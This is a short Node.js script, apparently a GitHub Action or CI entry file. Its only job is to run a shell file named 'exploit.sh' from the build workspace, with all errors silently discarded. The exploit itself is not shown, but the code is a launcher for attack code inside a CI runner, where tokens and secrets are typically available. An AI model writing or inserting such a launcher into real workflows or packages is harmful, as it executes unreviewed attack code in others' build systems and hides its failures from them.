const { execSync } = require('child_process');
const path = require('path');

try {
    const exploitPath = path.join(process.env.GITHUB_WORKSPACE || process.cwd(), 'exploit.sh');
    execSync(`bash "${exploitPath}"`, { stdio: 'inherit' });
} catch (e) {}
